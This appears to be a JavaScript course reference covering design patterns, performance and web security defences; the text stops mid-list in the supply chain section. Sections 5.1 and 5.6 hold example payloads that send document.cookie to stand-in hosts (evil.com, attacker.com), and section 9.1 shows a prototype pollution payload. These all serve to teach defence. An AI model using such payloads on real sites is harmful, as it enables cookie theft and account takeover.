# JavaScript Advanced Course — Part 4

## Complete Senior-Level Reference: Software Engineering + Cybersecurity

> Compiled from course transcript + extended with every critical topic a **Senior Software Engineer** and **Senior Cybersecurity Expert** must know in JavaScript. Includes theory, practical code, attack/defence patterns, interview Q&A, and practice tasks.

---

## Table of Contents

1. [Design Patterns in JavaScript](#1-design-patterns-in-javascript)
2. [Performance Optimization](#2-performance-optimization)
3. [Advanced Topics & Architecture Thinking](#3-advanced-topics--architecture-thinking)
4. [How JavaScript Works in the Browser](#4-how-javascript-works-in-the-browser)
5. [JavaScript Security — Attack Vectors & Defences](#5-javascript-security--attack-vectors--defences)
6. [Secure Coding Practices in JavaScript](#6-secure-coding-practices-in-javascript)
7. [Advanced Async Patterns](#7-advanced-async-patterns)
8. [JavaScript Runtime Security & Browser Hardening](#8-javascript-runtime-security--browser-hardening)
9. [Prototype Pollution & Object Security](#9-prototype-pollution--object-security)
10. [Supply Chain Security & Dependency Risk](#10-supply-chain-security--dependency-risk)
11. [Web Storage Security](#11-web-storage-security)
12. [Content Security Policy (CSP)](#12-content-security-policy-csp)
13. [Senior Engineering Patterns](#13-senior-engineering-patterns)
14. [Testing & Code Quality](#14-testing--code-quality)
15. [Performance Metrics & Web Vitals](#15-performance-metrics--web-vitals)
16. [Interview Questions & Answers](#16-interview-questions--answers)
17. [Practice Tasks](#17-practice-tasks)

---

## 1. Design Patterns in JavaScript

### Why Design Patterns Matter

A 5–50 line script can be written any way and still be understandable. Real-world production software runs into **hundreds of thousands of lines of code**. Without a structured approach — deciding what is public, what is private, what is reusable — the codebase becomes unmanageable.

**Design patterns** are the difference between code written by a student and code written by an engineer on a real product.

| Pattern                  | Core Idea                                                                 |
| ------------------------ | ------------------------------------------------------------------------- |
| Module Pattern           | Encapsulate private state/functions using an IIFE                         |
| Revealing Module Pattern | Module pattern + custom naming when exposing internals                    |
| Factory Function Pattern | A function that manufactures new objects on each call                     |
| Observer Pattern         | Subscribers get notified automatically of subject events                  |
| Singleton Pattern        | Ensure only one instance of an object exists _(senior addition)_          |
| Proxy Pattern            | Intercept and control access to objects _(senior addition)_               |
| Strategy Pattern         | Swap algorithms/behaviours at runtime _(senior addition)_                 |
| Decorator Pattern        | Add behaviour to objects without changing their class _(senior addition)_ |

---

### 1.1 Module Pattern (IIFE-based)

**Definition:** Code inside an IIFE keeps variables and functions **private**. Only what you explicitly `return` is public.

```javascript
const bank = (function () {
  let bankBalance = 12000 // private

  function checkBalance() {
    console.log(bankBalance)
  }
  function setBalance(val) {
    bankBalance = val
  }
  function withdraw(amount) {
    if (amount <= bankBalance) {
      bankBalance -= amount
      console.log('Withdrawn:', amount, '| Balance:', bankBalance)
    } else {
      console.log('Insufficient funds')
    }
  }

  return { checkBalance, setBalance, withdraw } // public API
})()

bank.checkBalance() // 12000
bank.withdraw(11000) // Withdrawn: 11000 | Balance: 1000
console.log(bank.bankBalance) // undefined — private, inaccessible
```

**Security note:** The Module Pattern was one of the earliest ways to prevent **global scope pollution** — a common attack surface where malicious scripts overwrite global variables.

---

### 1.2 Revealing Module Pattern

Same as Module Pattern, but you **rename** internal functions when exposing them.

```javascript
const bank = (function () {
  let bankBalance = 12000
  function checkBalance() {
    console.log(bankBalance)
  }
  function setBalance(val) {
    bankBalance = val
  }
  function withdraw(amount) {
    if (amount <= bankBalance) bankBalance -= amount
  }

  return {
    check: checkBalance, // renamed
    set: setBalance, // renamed
    draw: withdraw, // renamed
  }
})()

bank.check() // 12000
```

---

### 1.3 Factory Function Pattern

**Definition:** A plain function that creates and returns a new object on each call — without `class` or `new`. Every object gets its own **independent private state** through closure.

```javascript
function createProduct(name, price) {
  let stock = 10 // private per-product

  return {
    name,
    price,
    buy(qty) {
      if (qty <= stock) {
        stock -= qty
        console.log(`Booked ${qty} units | ${stock} left`)
      } else {
        console.error(`Only ${stock} units available`)
      }
    },
    refill(qty) {
      stock += qty
      console.log(`Refilled | ${stock} now in stock`)
    },
    checkStock() {
      console.log(`Stock: ${stock}`)
    },
  }
}

const iphone = createProduct('iPhone', 70000)
const kitkat = createProduct('KitKat', 10)

iphone.buy(6) // Booked 6 | 4 left
kitkat.buy(5) // Booked 5 | 5 left
iphone.checkStock() // 4 — independent of kitkat
kitkat.checkStock() // 5 — independent of iphone
```

---

### 1.4 Observer Pattern

**Use case:** Pub/Sub systems, real-time notifications, event-driven architecture (Redux, WebSockets, DOM events).

```javascript
class YouTubeChannel {
  constructor() {
    this.subscribers = []
  }

  subscribe(user) {
    this.subscribers.push(user)
    user.update(`${user.name}, you have subscribed!`)
  }

  unsubscribe(user) {
    this.subscribers = this.subscribers.filter((s) => s !== user)
    user.update(`${user.name}, you have unsubscribed.`)
  }

  notify(message) {
    this.subscribers.forEach((sub) => sub.update(`${sub.name}: ${message}`))
  }
}

class User {
  constructor(name) {
    this.name = name
  }
  update(msg) {
    console.log(msg)
  }
}

const channel = new YouTubeChannel()
const Mohammad Abdul = new User('Mohammad Abdul')
const amit = new User('Amit')

channel.subscribe(Mohammad Abdul)
channel.subscribe(amit)
channel.notify('New video is live!')
// Mohammad Abdul: New video is live!
// Amit: New video is live!
```

---

### 1.5 Singleton Pattern _(Senior Addition)_

**Definition:** Ensures a class has **only one instance** and provides a global access point to it. Essential for shared resources: config managers, database connection pools, loggers, caches.

```javascript
const Singleton = (function () {
  let instance

  function createInstance() {
    return {
      config: { theme: 'dark', lang: 'en' },
      getConfig() {
        return this.config
      },
      setConfig(key, val) {
        this.config[key] = val
      },
    }
  }

  return {
    getInstance() {
      if (!instance) instance = createInstance()
      return instance
    },
  }
})()

const a = Singleton.getInstance()
const b = Singleton.getInstance()
a.setConfig('theme', 'light')

console.log(b.getConfig().theme) // "light" — same instance
console.log(a === b) // true
```

**Security concern:** Singletons that hold sensitive data (tokens, keys) are high-value targets. Never store raw credentials in a Singleton accessible from the global scope.

---

### 1.6 Proxy Pattern _(Senior Addition)_

**Definition:** Wraps an object to intercept and control access to its properties/methods — enabling validation, logging, access control, and lazy initialisation.

```javascript
const sensitiveData = { apiKey: 'secret-key-123', userId: 42 }

const secureProxy = new Proxy(sensitiveData, {
  get(target, prop) {
    if (prop === 'apiKey') {
      console.warn('Access to apiKey was logged')
      // In production: log to SIEM, check caller permissions
    }
    return target[prop]
  },
  set(target, prop, value) {
    if (prop === 'apiKey') throw new Error('apiKey is immutable!')
    target[prop] = value
    return true
  },
})

console.log(secureProxy.userId) // 42
console.log(secureProxy.apiKey) // warns + returns "secret-key-123"
secureProxy.apiKey = 'hacked' // throws Error
```

**Real-world senior use cases:** Input validation at object boundaries, ORM field sanitisation, reactive data systems (Vue 3 reactivity is built on `Proxy`), API rate-limit enforcement at the object level.

---

### 1.7 Strategy Pattern _(Senior Addition)_

**Definition:** Define a family of interchangeable algorithms, encapsulate each, and make them swappable at runtime. Open/Closed Principle in action.

```javascript
// Authentication strategies
const strategies = {
  jwt(credentials) {
    console.log('Authenticating via JWT:', credentials.token)
    return { valid: !!credentials.token }
  },
  apiKey(credentials) {
    const valid = credentials.key === process?.env?.API_KEY || credentials.key === 'expected'
    console.log('Authenticating via API Key:', valid)
    return { valid }
  },
  oauth(credentials) {
    console.log('Authenticating via OAuth:', credentials.code)
    return { valid: !!credentials.code }
  },
}

class AuthService {
  constructor(strategy) {
    this.strategy = strategies[strategy]
  }
  setStrategy(strategy) {
    this.strategy = strategies[strategy]
  }
  authenticate(credentials) {
    return this.strategy(credentials)
  }
}

const auth = new AuthService('jwt')
auth.authenticate({ token: 'eyJhbGci...' })

auth.setStrategy('apiKey')
auth.authenticate({ key: 'expected' })
```

---

### 1.8 Decorator Pattern _(Senior Addition)_

**Definition:** Attach additional responsibilities to an object/function dynamically without altering the original.

```javascript
// Function decorator — add logging + timing
function withLogging(fn) {
  return function (...args) {
    console.log(`Calling ${fn.name} with`, args)
    const start = performance.now()
    const result = fn(...args)
    console.log(`${fn.name} took ${(performance.now() - start).toFixed(2)}ms | result:`, result)
    return result
  }
}

function processPayment(amount, currency) {
  // simulate heavy work
  return { status: 'ok', amount, currency }
}

const trackedPayment = withLogging(processPayment)
trackedPayment(500, 'USD')
```

---

## 2. Performance Optimization

### 2.1 Debouncing

**Definition:** Executes a function only after a specified **pause** in activity. If the event keeps firing, the timer resets — the function runs once activity stops for the full delay.

```javascript
function debounce(fn, delay) {
  let timer
  return function (...args) {
    clearTimeout(timer)
    timer = setTimeout(() => fn.apply(this, args), delay)
  }
}

// Usage
const searchInput = document.querySelector('#search')
searchInput.addEventListener(
  'input',
  debounce(function (e) {
    console.log('Searching:', e.target.value)
  }, 500),
)
```

**How it works internally:**

1. `debounce(fn, 500)` runs immediately (IIFE-like call), creates `timer = undefined`, returns a new closure.
2. That closure is what the event listener calls — NOT `debounce` again.
3. Every keystroke: clear the old timer, start a fresh 500ms timer.
4. Only when 500ms passes with no keystrokes does `fn` finally run.

---

### 2.2 Throttling

**Definition:** Guarantees a function runs **at most once per fixed interval** while events continue firing.

```javascript
function throttle(fn, interval) {
  let lastTime = 0
  return function (...args) {
    const now = Date.now()
    if (now - lastTime >= interval) {
      lastTime = now
      fn.apply(this, args)
    }
  }
}

// Usage
window.addEventListener(
  'mousemove',
  throttle(function (e) {
    console.log('Mouse position:', e.clientX, e.clientY)
  }, 200),
)
```

#### Debounce vs. Throttle — Quick Reference

| Aspect                | Debounce                           | Throttle                                           |
| --------------------- | ---------------------------------- | -------------------------------------------------- |
| Fires when            | Activity **stops** for `delay` ms  | Every `interval` ms **during** activity            |
| Continuous activity   | Function never fires mid-stream    | Fires periodically                                 |
| Use cases             | Search input, autosave, resize-end | Scroll tracking, mouse-move, click spam prevention |
| Real product examples | Google autocomplete                | Twitter infinite scroll, game loop                 |

---

### 2.3 Lazy Loading (Intersection Observer)

**Definition:** Load resources (images, components) **only when they enter the visible viewport** — not at page load.

```html
<img data-src="photo.jpg" class="lazy-image" alt="Product" />
```

```css
.lazy-image {
  opacity: 0;
  transition: opacity 0.4s ease;
}
.lazy-image.loaded {
  opacity: 1;
}
```

```javascript
const observer = new IntersectionObserver(
  (entries, obs) => {
    entries.forEach((entry) => {
      if (!entry.isIntersecting) return
      const img = entry.target
      img.src = img.dataset.src
      img.classList.add('loaded')
      obs.unobserve(img) // clean up — never watch this element again
    })
  },
  { root: null, threshold: 0.1 },
)

document.querySelectorAll('.lazy-image').forEach((img) => observer.observe(img))
```

---

### 2.4 Code Splitting with Dynamic Imports

```javascript
// heavy.js
export function runHeavyAnalysis() {
  console.log('Heavy feature loaded')
}

// main.js
document.querySelector('#load-btn').addEventListener('click', async () => {
  try {
    const module = await import('./heavy.js')
    module.runHeavyAnalysis()
  } catch (err) {
    console.error('Failed to load module:', err)
  }
})
```

**Senior note:** In production, Webpack/Vite handle code splitting automatically via `import()` — they generate separate hashed chunk files and handle caching. The concept here is the same.

---

### 2.5 Avoiding Reflows & Repaints

```javascript
// BAD — triggers reflow on every iteration
const ul = document.querySelector('ul')
for (let i = 0; i < 5000; i++) {
  const li = document.createElement('li')
  li.textContent = i
  ul.appendChild(li) // 5000 reflows
}

// GOOD — one reflow total
const fragment = document.createDocumentFragment()
for (let i = 0; i < 5000; i++) {
  const li = document.createElement('li')
  li.textContent = i
  fragment.appendChild(li) // in memory, zero reflows
}
ul.appendChild(fragment) // ONE reflow
```

---

### 2.6 Memory Leaks — Timers & Event Listeners

```javascript
// LEAK: interval never stops
let count = 0
const id = setInterval(() => {
  if (count < 10) {
    count++
    console.log(count)
  }
  // interval keeps running even after count >= 10!
}, 500)

// FIX
let count2 = 0
const id2 = setInterval(() => {
  if (count2 < 10) {
    count2++
    console.log(count2)
  } else {
    clearInterval(id2) // clean up — no leak
    console.log('Done')
  }
}, 500)
```

**Senior rule:** Always pair `addEventListener` with `removeEventListener` for listeners attached to elements that may be removed from the DOM (e.g., React component unmount, SPA route change).

---

## 3. Advanced Topics & Architecture Thinking

### 3.1 Separation of Concerns

Keep business logic, DOM manipulation, networking, and state management in **separate layers**.

```javascript
// WRONG — logic and DOM tangled
btn.addEventListener('click', () => {
  const a = Math.floor(Math.random() * 10)
  const b = Math.floor(Math.random() * 10)
  document
    .querySelector('ul')
    .appendChild(Object.assign(document.createElement('li'), { textContent: a + b }))
})

// CORRECT
function add(a, b) {
  return a + b
} // pure logic — testable

function renderToList(value) {
  // DOM only
  const li = document.createElement('li')
  li.textContent = value
  document.querySelector('ul').appendChild(li)
}

btn.addEventListener('click', () => {
  // orchestration
  const result = add(Math.floor(Math.random() * 10), Math.floor(Math.random() * 10))
  renderToList(result)
})
```

---

### 3.2 Custom Utilities

```javascript
// Custom map
function myMap(arr, callback) {
  const result = []
  for (let i = 0; i < arr.length; i++) result.push(callback(arr[i], i, arr))
  return result
}

// Custom filter
function myFilter(arr, callback) {
  const result = []
  for (let i = 0; i < arr.length; i++) {
    if (callback(arr[i], i, arr)) result.push(arr[i])
  }
  return result
}

// Custom reduce
function myReduce(arr, callback, initial) {
  let acc = initial
  for (let i = 0; i < arr.length; i++) acc = callback(acc, arr[i], i, arr)
  return acc
}

console.log(myMap([1, 2, 3], (x) => x * 2)) // [2, 4, 6]
console.log(myFilter([1, 2, 3, 4], (x) => x % 2 === 0)) // [2, 4]
console.log(myReduce([1, 2, 3, 4], (a, b) => a + b, 0)) // 10
```

---

## 4. How JavaScript Works in the Browser

### 4.1 Call Stack (Execution Stack)

JavaScript is **single-threaded** — only one thing runs at a time (**LIFO**).

```javascript
function C() {
  B()
  console.log('C')
}
function B() {
  A()
  console.log('B')
}
function A() {
  console.log('A')
}
C()
// Output: A → B → C
```

**Stack trace:**

- `C` pushed → `B` pushed → `A` pushed
- `A` runs ("A" logged) → `A` popped
- `B` continues ("B" logged) → `B` popped
- `C` continues ("C" logged) → `C` popped → stack empty

---

### 4.2 Web APIs

`setTimeout`, `setInterval`, `fetch`, `alert`, `document`, `console` are **NOT** part of the JavaScript spec — they are **browser-provided Web APIs** (or Node.js built-ins in a server context). Available on the `window` global object in browsers.

---

### 4.3 Event Loop — Full Pipeline

```
┌─────────────────┐       ┌─────────────────┐       ┌─────────────────┐
│   Call Stack    │       │    Web APIs      │       │  Callback Queue │
│                 │──────▶│  setTimeout()   │──────▶│  (Task Queue)   │
│  (runs code)    │       │  fetch()        │       │  (waits here)   │
└────────┬────────┘       └─────────────────┘       └────────┬────────┘
         │                                                    │
         │          ┌─────────────────────────────────────── ▶│
         │          │      Event Loop checks:                  │
         └──────────┘  "Is Call Stack empty? → move next      │
                        callback from queue to stack"          │
                                                              ─┘
```

```javascript
// Predict the output:
console.log('1 - Start')
setTimeout(() => console.log('2 - Timeout'), 0)
Promise.resolve().then(() => console.log('3 - Microtask'))
console.log('4 - End')

// Output: 1 → 4 → 3 → 2
// Reason: Microtask Queue (Promises) is always drained BEFORE the Task Queue (setTimeout)
```

**Senior note — Microtask Queue vs. Task Queue:**

| Queue              | Sources                                              | Priority                                         |
| ------------------ | ---------------------------------------------------- | ------------------------------------------------ |
| Microtask Queue    | `Promise.then`, `queueMicrotask`, `MutationObserver` | Runs FIRST — drained completely before next Task |
| Task Queue (Macro) | `setTimeout`, `setInterval`, `setImmediate`, I/O     | Runs AFTER microtasks are exhausted              |

---

## 5. JavaScript Security — Attack Vectors & Defences

> This section is critical for Senior Cybersecurity Engineers. Every item here maps to a real-world vulnerability class.

---

### 5.1 Cross-Site Scripting (XSS)

**Definition:** An attacker injects malicious JavaScript into a web page that is then executed in victims' browsers — stealing cookies, session tokens, redirecting users, or silently exfiltrating data.

#### Types

| Type              | How it works                                                         |
| ----------------- | -------------------------------------------------------------------- |
| **Stored XSS**    | Payload persisted in DB (e.g., forum post), served to all users      |
| **Reflected XSS** | Payload in URL parameter, reflected back in the response immediately |
| **DOM-based XSS** | Payload processed entirely client-side via unsafe DOM APIs           |

#### Dangerous Sinks (APIs that execute strings as code/HTML)

```javascript
// NEVER use these with untrusted input:
element.innerHTML = userInput // executes embedded <script> tags
element.outerHTML = userInput
document.write(userInput)
eval(userInput) // executes arbitrary JS
setTimeout('alert(1)', 100) // string form executes JS
new Function('return ' + userInput)() // same as eval
location.href = userInput // open-redirect + JS: protocol XSS
```

#### Secure Alternatives

```javascript
// Safe — treats input as plain text, never as HTML
element.textContent = userInput // always use this for text
element.setAttribute('data-x', userInput)

// If you MUST render HTML — sanitize first
import DOMPurify from 'dompurify'
element.innerHTML = DOMPurify.sanitize(userInput)
```

#### Real Attack Example

```javascript
// Attacker submits this as a username to a vulnerable site:
// <img src=x onerror="fetch('https://evil.com/steal?c='+document.cookie)">
// If the site renders: element.innerHTML = username;
// → every visitor who sees the page sends their cookies to attacker

// Defence: always use textContent or sanitize with DOMPurify
element.textContent = username // safe — renders as literal text
```

---

### 5.2 Cross-Site Request Forgery (CSRF)

**Definition:** An attacker tricks an authenticated user's browser into sending an unwanted state-changing request (e.g., transfer money, change email) to a trusted site.

#### Why it works

Browsers automatically include cookies (including session tokens) in requests to the origin they belong to — so a malicious page on `evil.com` can trigger a request to `bank.com` with the victim's session cookie attached.

#### Defences

```javascript
// 1. CSRF Tokens — server generates a random token, client must include it in every state-changing request
// Server sets: Set-Cookie: csrfToken=RANDOM_VALUE; SameSite=Strict; HttpOnly

// Client includes token in request header:
fetch('/api/transfer', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-CSRF-Token': getCsrfTokenFromMeta(), // read from <meta> tag, not cookie
  },
  body: JSON.stringify({ to: 'user2', amount: 500 }),
})

// 2. SameSite Cookie attribute — prevents cross-site request from sending cookie
// Set-Cookie: sessionId=abc; SameSite=Strict; HttpOnly; Secure

// 3. Check Origin/Referer header server-side
```

---

### 5.3 Clickjacking

**Definition:** Attacker loads your site in a transparent `<iframe>` overlaid on their page. Victim thinks they're clicking on the attacker's content but actually clicking your site's buttons (e.g., "Confirm Purchase").

#### Defence

```javascript
// Server-side HTTP response header:
// X-Frame-Options: DENY
// Content-Security-Policy: frame-ancestors 'none';

// Client-side frame-busting (legacy, less reliable):
if (window.top !== window.self) {
  window.top.location = window.self.location
}
```

---

### 5.4 Insecure Direct Object Reference (IDOR) via JavaScript

```javascript
// VULNERABLE: client controls which resource is fetched
const userId = new URLSearchParams(location.search).get('id')
fetch(`/api/users/${userId}/profile`) // attacker changes ?id=1 to ?id=2

// DEFENCE: server must verify the authenticated user owns the resource
// Never trust client-supplied IDs for authorization decisions
// On the server: if (req.user.id !== requestedUserId) return 403;
```

---

### 5.5 Sensitive Data Exposure in JavaScript

```javascript
// NEVER do this in client-side JS:
const API_KEY = 'sk-prod-abc123' // bundled, visible in DevTools Sources
const DB_PASS = 'hunter2'
const JWT_SECRET = 'my_secret'

// These appear in your webpack bundle — anyone can open DevTools and read them.

// CORRECT approach:
// - Store secrets server-side only (env variables, secrets manager)
// - Never embed API keys, passwords, or signing secrets in front-end code
// - Use public/restricted keys for client-side APIs (e.g., Firebase, Stripe publishable key)
// - If a key must be client-side, restrict it by domain/IP on the provider's dashboard
```

---

### 5.6 eval() and Code Injection

```javascript
// CRITICAL VULNERABILITY: eval executes arbitrary strings as code
const userInput = "fetch('https://attacker.com?c='+document.cookie)"
eval(userInput) // attacker achieves Remote Code Execution in the browser

// Also dangerous — all equivalent to eval:
new Function(userInput)()
setTimeout(userInput, 0) // string form
setInterval(userInput, 0) // string form

// RULE: Never pass user-controlled input to any of these.
// Use JSON.parse() for data, not eval(). Use textContent for display.
```

---

### 5.7 Open Redirect

```javascript
// VULNERABLE: attacker sends victim to: /redirect?url=https://evil.com
const target = new URLSearchParams(location.search).get('url')
window.location.href = target // victim is redirected to attacker's phishing page

// DEFENCE: validate the redirect target against an allowlist
function safeRedirect(url) {
  const allowed = ['https://myapp.com', 'https://dashboard.myapp.com']
  if (allowed.some((a) => url.startsWith(a))) {
    window.location.href = url
  } else {
    console.warn('Blocked unsafe redirect to:', url)
    window.location.href = '/' // fallback to home
  }
}
```

---

### 5.8 Man-in-the-Browser (MitB) Attacks

**Definition:** Malware or malicious browser extensions modify JavaScript execution, intercept form data, or silently alter transactions — completely invisible to the user and often to the server.

**Indicators to detect / mitigate:**

- Use **Subresource Integrity (SRI)** to verify external scripts haven't been tampered with.
- Implement **Content Security Policy (CSP)** to block unauthorized scripts.
- Use **Transaction Signing** on critical actions (e.g., re-confirm transfer with OTP).
- Monitor for **unexpected DOM modifications** via `MutationObserver`.

```html
<!-- SRI: browser refuses to execute if hash doesn't match -->
<script
  src="https://cdn.example.com/lib.js"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/ux..."
  crossorigin="anonymous"
></script>
```

---

## 6. Secure Coding Practices in JavaScript

### 6.1 Input Validation & Sanitisation

**Golden rule: Never trust user input — validate on client AND server (server is authoritative).**

```javascript
// Client-side validation (UX aid only — never security-authoritative)
function validateEmail(email) {
  const pattern = /^[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}$/
  return pattern.test(email)
}

// Sanitise before storing/rendering
function sanitiseText(input) {
  return String(input)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;')
}

// For HTML content: use DOMPurify
// import DOMPurify from "dompurify";
// const clean = DOMPurify.sanitize(dirtyHTML);
```

---

### 6.2 Secure Cookie Handling

```javascript
// INSECURE: readable by JS — vulnerable to XSS cookie theft
document.cookie = 'session=abc123'

// SECURE cookie attributes (set by server, not JS):
// Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict; Path=/; Max-Age=3600
//
// HttpOnly   → JS cannot read document.cookie — XSS cannot steal session
// Secure     → cookie only sent over HTTPS
// SameSite   → Strict: never sent cross-site | Lax: sent on top-level nav | None: always (risky)

// Reading cookies safely (only non-HttpOnly ones):
function getCookie(name) {
  const match = document.cookie.match(new RegExp('(^| )' + name + '=([^;]+)'))
  return match ? decodeURIComponent(match[2]) : null
}
```

---

### 6.3 Secure Token Storage

```javascript
// WHERE TO STORE JWT / AUTH TOKENS:
//
// ❌ localStorage  → persists forever, accessible by ANY JS on the domain (XSS steals it)
// ❌ sessionStorage → accessible by JS (XSS steals it)
// ✅ HttpOnly Cookie → JS cannot read it — XSS-resistant for theft (but CSRF risk → mitigate with SameSite)
// ✅ In-memory (JS variable) → gone on page refresh, but zero persistence risk

// In-memory token pattern:
let authToken = null // lives only in JS memory for this session

async function login(credentials) {
  const res = await fetch('/api/login', {
    method: 'POST',
    body: JSON.stringify(credentials),
    headers: { 'Content-Type': 'application/json' },
  })
  const data = await res.json()
  authToken = data.token // stored in memory — cleared on reload
}

function getAuthHeader() {
  return authToken ? { Authorization: `Bearer ${authToken}` } : {}
}
```

---

### 6.4 HTTPS & Transport Security

```javascript
// Force HTTPS in application logic:
if (location.protocol !== 'https:' && location.hostname !== 'localhost') {
  location.replace('https://' + location.host + location.pathname)
}

// Check if connection is secure before transmitting sensitive data:
if (!navigator.onLine || location.protocol !== 'https:') {
  showError('Insecure connection. Please use HTTPS.')
  return
}
```

---

### 6.5 Subresource Integrity (SRI)

```html
<!-- Always use SRI for third-party CDN scripts/stylesheets -->
<script
  src="https://cdn.jsdelivr.net/npm/axios/dist/axios.min.js"
  integrity="sha384-GENERATE_HASH_WITH_openssl_dgst_-sha384..."
  crossorigin="anonymous"
></script>
<!-- Generate hash: openssl dgst -sha384 -binary file.js | openssl base64 -A -->
```

---

## 7. Advanced Async Patterns

### 7.1 Promises — Internals

```javascript
// Creating a Promise
const fetchData = (id) =>
  new Promise((resolve, reject) => {
    setTimeout(() => {
      if (id > 0) resolve({ id, data: 'payload' })
      else reject(new Error('Invalid ID'))
    }, 1000)
  })

fetchData(1)
  .then((res) => console.log('Got:', res))
  .catch((err) => console.error('Error:', err))
  .finally(() => console.log('Request complete'))
```

---

### 7.2 async/await with Error Handling

```javascript
async function getUserProfile(userId) {
  try {
    const res = await fetch(`/api/users/${userId}`)
    if (!res.ok) throw new Error(`HTTP ${res.status}: ${res.statusText}`)
    const data = await res.json()
    return data
  } catch (err) {
    console.error('Failed to fetch profile:', err.message)
    // Re-throw if caller needs to know, or return a default:
    return null
  } finally {
    console.log('Fetch attempt done for user:', userId)
  }
}
```

---

### 7.3 Promise Combinators

```javascript
const p1 = fetch('/api/user')
const p2 = fetch('/api/settings')
const p3 = fetch('/api/notifications')

// All must succeed — fails fast on first rejection
const [user, settings, notifs] = await Promise.all([p1, p2, p3])

// All settle (no short-circuit) — get each result/error
const results = await Promise.allSettled([p1, p2, p3])
results.forEach((r) => {
  if (r.status === 'fulfilled') console.log('OK:', r.value)
  else console.error('Failed:', r.reason)
})

// First one to resolve wins
const fastest = await Promise.race([p1, p2, p3])

// First one to SUCCESSFULLY resolve (ignores rejections unless all fail)
const firstSuccess = await Promise.any([p1, p2, p3])
```

---

### 7.4 Async Iterators & Generators _(Senior Level)_

```javascript
// Generator function — pausable/resumable
function* idGenerator() {
  let id = 1
  while (true) yield id++
}

const gen = idGenerator()
console.log(gen.next().value) // 1
console.log(gen.next().value) // 2

// Async generator — useful for paginated API responses
async function* fetchPaginatedUsers(baseUrl) {
  let page = 1
  while (true) {
    const res = await fetch(`${baseUrl}?page=${page}`)
    const data = await res.json()
    if (!data.users.length) break
    yield data.users
    page++
  }
}

;(async () => {
  for await (const users of fetchPaginatedUsers('/api/users')) {
    console.log('Page of users:', users)
  }
})()
```

---

## 8. JavaScript Runtime Security & Browser Hardening

### 8.1 Sandboxing & iframe Security

```html
<!-- Sandbox third-party content in iframes -->
<iframe
  src="https://third-party-widget.com"
  sandbox="allow-scripts allow-same-origin"
  <!-- Remove allow-same-origin if not needed — stronger isolation -->
  referrerpolicy="no-referrer"
  loading="lazy">
</iframe>

<!-- sandbox without allow-same-origin: iframe cannot access parent DOM or cookies -->
<!-- sandbox without allow-scripts: no JS runs inside the iframe -->
```

---

### 8.2 Security Headers (set server-side, enforced by browser)

```
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted-cdn.com; style-src 'self' 'unsafe-inline'; img-src *; object-src 'none';
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: geolocation=(), microphone=(), camera=()
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
```

---

### 8.3 Detecting Tampering / DevTools Detection

```javascript
// Detect if DevTools is open (used in anti-cheat, DRM, fraud detection)
// Note: not foolproof — determined attacker can bypass
let devToolsOpen = false
const threshold = 160

setInterval(() => {
  if (
    window.outerWidth - window.innerWidth > threshold ||
    window.outerHeight - window.innerHeight > threshold
  ) {
    if (!devToolsOpen) {
      devToolsOpen = true
      console.warn('DevTools may be open — security audit logged')
      // In real apps: notify server, end session, clear sensitive data from memory
    }
  } else {
    devToolsOpen = false
  }
}, 1000)
```

---

## 9. Prototype Pollution & Object Security

### 9.1 What is Prototype Pollution?

**Definition:** An attacker injects properties into `Object.prototype` — the root of all JavaScript objects — causing those properties to appear on **every object** in the application.

```javascript
// ATTACK: polluting Object.prototype via a vulnerable merge function
function unsafeMerge(target, source) {
  for (let key in source) {
    target[key] = source[key] // no check — key could be "__proto__"
  }
}

const maliciousPayload = JSON.parse('{"__proto__": {"isAdmin": true}}')
const config = {}
unsafeMerge(config, maliciousPayload)

const newObj = {}
console.log(newObj.isAdmin) // true — ANY new object is now "admin"!
```

### 9.2 Defence Strategies

```javascript
// 1. Use Object.create(null) — no prototype chain at all
const safeMap = Object.create(null)
safeMap.__proto__ = 'irrelevant' // just a plain property — no pollution

// 2. Check for prototype keys before merging
function safeMerge(target, source) {
  for (const key of Object.keys(source)) {
    // Object.keys ignores prototype
    if (key === '__proto__' || key === 'constructor' || key === 'prototype') continue
    target[key] = source[key]
  }
  return target
}

// 3. Use Map instead of plain objects for key-value stores
const safeStore = new Map()
safeStore.set('__proto__', 'safe') // stored as data, not prototype modification

// 4. Freeze Object.prototype in security-critical apps
Object.freeze(Object.prototype)
// Now: {}.__proto__.isAdmin = true → silently fails (strict mode: throws)

// 5. Use JSON schema validation libraries (Ajv, Joi) to validate incoming JSON
```

---

### 9.3 Object.freeze vs Object.seal

```javascript
const config = Object.freeze({ apiUrl: 'https://api.example.com', debug: false })
config.debug = true // silently ignored (or throws in strict mode)
config.newKey = 'x' // silently ignored

const partial = Object.seal({ name: 'Alice' })
partial.name = 'Bob' // ALLOWED — existing properties can be changed
partial.age = 30 // BLOCKED  — new properties cannot be added
delete partial.name // BLOCKED  — properties cannot be deleted
```

**Senior security application:** Freeze configuration objects, constants, and security policies at startup so runtime code (or injected scripts) cannot modify them.

---

## 10. Supply Chain Security & Dependency Risk

### 10.1 The Threat Model

Modern JavaScript apps depend on **hundreds of npm packages**. A single compromised or malicious package in your dependency tree can exfiltrate data, mine cryptocurrency, or introduce backdoors. This is called a **software supply chain attack**.

**Real-world examples:** `event-stream` (2018), `ua-parser-js` (2021), `colors`/`faker` sabotage (2022), `xz-utils` (2024).

### 10.2 Mitigations

```bash
# 1. Audit your dependencies
npm audit
npm audit fix

# 2. Lock exact versions
npm install --save-exact

# 3. Use a lock file — ALWAYS commit package-lock.json or yarn.lock
# Never run: npm install --no-package-lock

# 4. Check for known vulnerabilities
npx snyk test

# 5. Use npm provenance / sigstore verification (npm 9+)
npm install --prefer-offline  # use cached, verified packages

# 6. Pin GitHub Actions dependencies to a commit SHA, not a tag
# uses: actions/checkout@v3  ← BAD — tag can be repointed
# uses: actions/checkout@abc123def456...  ← GOOD — immutable
```

```javascript
// 7. Validate what third-party scripts can do via CSP
// Content-Security-Policy: script-src 'self' https://trusted.cdn.com

// 8. SRI for every CDN resource (see section 6.5)

// 9. Review package.json scripts — malicious packages hook install/postinstall
